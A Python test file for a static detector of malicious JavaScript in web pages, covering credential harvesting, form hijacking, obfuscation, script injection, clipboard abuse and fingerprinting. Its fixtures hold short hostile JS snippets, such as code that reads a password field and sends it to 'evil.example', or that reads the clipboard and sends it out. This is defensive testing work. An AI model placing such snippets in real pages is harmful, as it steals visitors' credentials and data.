"""M47 — Browser runtime & malicious-JS intelligence tests.

All inputs are static HTML strings; nothing is ever executed. Tests cover
each detection category, evidence/provenance contract, bounded processing
and adversarial inputs.
"""

import pytest

from advanced_module.browser_intel import (
    DETECTOR_ID, SIGNATURE_SET_VERSION, analyze_browser_intelligence,
)
from advanced_module.service import run_advanced_detection


def _html(body: str, page: str = "https://example.com/login") -> str:
    return f"<html><head></head><body>{body}</body></html>"


def _ids(res):
    return {s["id"].split("@")[0] for s in res["signals"]}


def _sig(res, sig_id):
    return [s for s in res["signals"] if s["id"].startswith(sig_id)]


# ── Contract / lifecycle ────────────────────────────────────────────────────

def test_no_html_unavailable():
    res = analyze_browser_intelligence(None, "https://x.com")
    assert res["status"] == "unavailable" and res["reason"] == "no_html_captured"


def test_non_string_html_unavailable():
    res = analyze_browser_intelligence(b"<html></html>", "https://x.com")
    assert res["status"] == "unavailable"


def test_oversize_html_unavailable():
    res = analyze_browser_intelligence("x" * (6 * 1024 * 1024), "https://x.com")
    assert res["status"] == "unavailable"


def test_malformed_html_fails_or_completes_safely():
    res = analyze_browser_intelligence("<html><script>if(<<<", "https://x.com")
    assert res["status"] in ("completed", "failed", "partial")


def test_no_scripts_completes_empty():
    res = analyze_browser_intelligence(_html("<p>hello</p>"), "https://x.com")
    assert res["status"] == "completed"
    assert res["metrics"]["signatures_matched"] == 0
    assert res["signals"] == []


def test_contract_keys_and_provenance():
    res = analyze_browser_intelligence(
        _html("<script>eval(atob('AAAA'));</script>"), "https://x.com")
    assert res["detector_id"] == DETECTOR_ID
    assert res["detector_version"]
    assert res["metrics"]["signature_set_version"] == SIGNATURE_SET_VERSION
    for s in res["signals"]:
        assert s["severity"] in ("info", "low", "medium", "high", "critical")
        ev = s["evidence"]
        assert ev.get("signature_set_version") == SIGNATURE_SET_VERSION
        assert ev.get("confidence") in ("high", "medium", "low")
        assert "page_host" in ev


# ── Category coverage ───────────────────────────────────────────────────────

def test_credential_harvesting_detected():
    js = """
    var pw = document.getElementById('password');
    document.querySelector('input[type=password]').value;
    form.addEventListener('submit', function(e){ e.preventDefault();
        fetch('/collect', {method:'POST', body: JSON.stringify({p: pw.value})});
    });
    """
    res = analyze_browser_intelligence(_html(f"<script>{js}</script>"))
    ids = _ids(res)
    assert "cred_password_dom_ref" in ids
    assert "cred_submit_handler" in ids
    assert "cred_input_serialise" in ids or "cred_exfil_proximity" in ids


def test_credential_exfil_proximity_high():
    js = ("var p = document.querySelector('[type=password]'); "
          "fetch('https://evil.example/steal?d='+p.value);")
    res = analyze_browser_intelligence(_html(f"<script>{js}</script>"))
    hits = _sig(res, "cred_exfil_proximity")
    assert hits and hits[0]["severity"] == "high"
    assert hits[0]["evidence"]["correlations"]


def test_form_hijacking_detected():
    js = "document.forms[0].action='https://evil.example/c'; f.setAttribute('action','/x');"
    res = analyze_browser_intelligence(_html(f"<script>{js}</script>"))
    assert "form_action_overwrite" in _ids(res)


def test_event_listeners_detected():
    js = ("document.addEventListener('copy',h); x.onpaste=h; "
          "addEventListener('visibilitychange',h); addEventListener('contextmenu',h);")
    res = analyze_browser_intelligence(_html(f"<script>{js}</script>"))
    ids = _ids(res)
    assert {"evt_clipboard_listeners", "evt_visibility_blur",
            "evt_contextmenu_block"} <= ids


def test_obfuscation_detected():
    js = ("eval(atob('YWJjZA==')); var _0x1a2b=function(){return 1}; "
          "var s=String.fromCharCode(104,105)+String.fromCharCode(33);")
    res = analyze_browser_intelligence(_html(f"<script>{js}</script>"))
    ids = _ids(res)
    assert "obf_eval_blob" in ids and "obf_string_array" in ids
    assert "obf_charcode_chain" in ids


def test_jsfuck_density_detected():
    js = "[" + "]()!+" * 40  # >120 bracket/operator chars
    res = analyze_browser_intelligence(_html(f"<script>{js}</script>"))
    assert "obf_jsfuck_density" in _ids(res)


def test_dynamic_injection_detected():
    js = ("var s=document.createElement('script'); s.src='https://cdn.evil/x.js'; "
          "document.body.appendChild(s); el.innerHTML='<b>x</b>'; import('/m.js');")
    res = analyze_browser_intelligence(_html(f"<script>{js}</script>"))
    ids = _ids(res)
    assert {"inj_script_element", "inj_innerhtml_script", "inj_import_dynamic"} <= ids


def test_clipboard_abuse_detected():
    js = "navigator.clipboard.readText().then(t=>fetch('/c?d='+t)); navigator.clipboard.writeText('x');"
    res = analyze_browser_intelligence(_html(f"<script>{js}</script>"))
    ids = _ids(res)
    assert "clip_read" in ids and "clip_write" in ids


def test_storage_access_detected():
    js = "localStorage.setItem('user_password','x'); document.cookie='sess=abcdef0123456789abcdef0123456789'; indexedDB.open('k');"
    res = analyze_browser_intelligence(_html(f"<script>{js}</script>"))
    ids = _ids(res)
    assert {"store_cred_keys", "store_cookie_write", "store_indexeddb"} <= ids


def test_redirect_manipulation_detected():
    js = "top.location='https://evil.example'; history.pushState({},'','/fake'); location.replace('/go');"
    res = analyze_browser_intelligence(_html(f"<script>{js}</script>"))
    ids = _ids(res)
    assert {"redir_top_frame", "redir_history_spoof", "redir_location_set"} <= ids


def test_fingerprinting_detected():
    js = ("var c=document.createElement('canvas').getContext('2d'); c.toDataURL(); "
          "gl.getParameter(gl.getExtension('WEBGL_debug_renderer_info').UNMASKED_RENDERER_WEBGL); "
          "navigator.getBattery(); new OfflineAudioContext(1,1,1); navigator.deviceMemory;")
    res = analyze_browser_intelligence(_html(f"<script>{js}</script>"))
    ids = _ids(res)
    assert {"fp_canvas", "fp_webgl_vendor", "fp_battery", "fp_audio",
            "fp_device_props"} <= ids


def test_anti_analysis_detected():
    js = "debugger; if(window.outerWidth-window.innerWidth>160){/*devtools*/}"
    res = analyze_browser_intelligence(_html(f"<script>{js}</script>"))
    ids = _ids(res)
    assert "aa_debugger_stmt" in ids and "aa_devtools_detect" in ids


# ── Endpoint extraction & correlation ───────────────────────────────────────

def test_third_party_endpoints_extracted():
    js = "fetch('https://api.evil-c2.example/collect'); img.src='https://tracker.bad.net/p.gif';"
    res = analyze_browser_intelligence(
        _html(f"<script>{js}</script>"), page_url="https://login.example.com/x")
    m = res["metrics"]
    assert "api.evil-c2.example" in m["third_party_endpoint_hosts"]
    assert "tracker.bad.net" in m["third_party_endpoint_hosts"]
    assert "login.example.com" not in m["third_party_endpoint_hosts"]
    assert "js_third_party_endpoints" in _ids(res)


def test_same_origin_endpoints_not_flagged_third_party():
    js = "fetch('https://login.example.com/api/session');"
    res = analyze_browser_intelligence(
        _html(f"<script>{js}</script>"), page_url="https://login.example.com/x")
    assert res["metrics"]["third_party_endpoint_hosts"] == []


def test_ti_context_correlation_signal():
    js = "fetch('https://api.evil-c2.example/x');"
    res = analyze_browser_intelligence(
        _html(f"<script>{js}</script>"),
        page_url="https://login.example.com/x",
        context={"ti_details": {"ti_hits": 2, "ti_sources": ["openphish"]}})
    assert res["metrics"]["context_ti_hits"] == 2
    assert "js_endpoints_with_ti_context" in _ids(res)


def test_external_script_hosts_recorded_not_fetched():
    html = _html("<script src='https://cdn.evil.example/a.js'></script>"
                 "<script>var x=1;</script>")
    res = analyze_browser_intelligence(html, page_url="https://x.com")
    assert "cdn.evil.example" in res["metrics"]["external_script_hosts"]


# ── Adversarial / bounded ───────────────────────────────────────────────────

def test_signal_cap_respected():
    # Trigger many distinct signatures at once.
    js = ";".join([
        "eval(atob('x'))", "debugger", "document.cookie='a=1'",
        "localStorage.setItem('password','x')", "navigator.clipboard.readText()",
        "top.location='https://e.com'", "history.pushState({})",
        "document.write('x')", "import('/m.js')", "new Function('x')",
    ])
    res = analyze_browser_intelligence(_html(f"<script>{js}</script>"))
    assert len(res["signals"]) <= 25
    assert res["metrics"]["signal_count"] == len(res["signals"])


def test_reDoS_safe_long_input():
    # Long repetitive input must not hang; bounded by script-byte cap.
    js = "a" * (MAX := 400 * 1024) + "eval("
    res = analyze_browser_intelligence(_html(f"<script>{js}</script>"))
    assert res["status"] in ("completed", "partial", "unavailable", "failed")


def test_never_executes_javascript():
    # A payload that would throw/exfiltrate if executed must only be scanned.
    js = "throw new Error('PWNED'); document.title='PWNED';"
    res = analyze_browser_intelligence(_html(f"<script>{js}</script>"))
    assert res["status"] in ("completed", "partial")


def test_integration_via_run_advanced_detection():
    html = _html("<script>navigator.clipboard.readText(); debugger;</script>")
    out = run_advanced_detection(html=html, page_url="https://x.com",
                                 context={"ti_details": {"ti_hits": 0}})
    assert "browser_intel" in out["detectors"]
    det = out["detectors"]["browser_intel"]
    assert det["detector_id"] == DETECTOR_ID
    assert det["status"] in ("completed", "partial", "failed", "unavailable")


def test_no_html_integration_unavailable():
    out = run_advanced_detection(html=None, page_url="https://x.com")
    assert out["detectors"]["browser_intel"]["status"] == "unavailable"
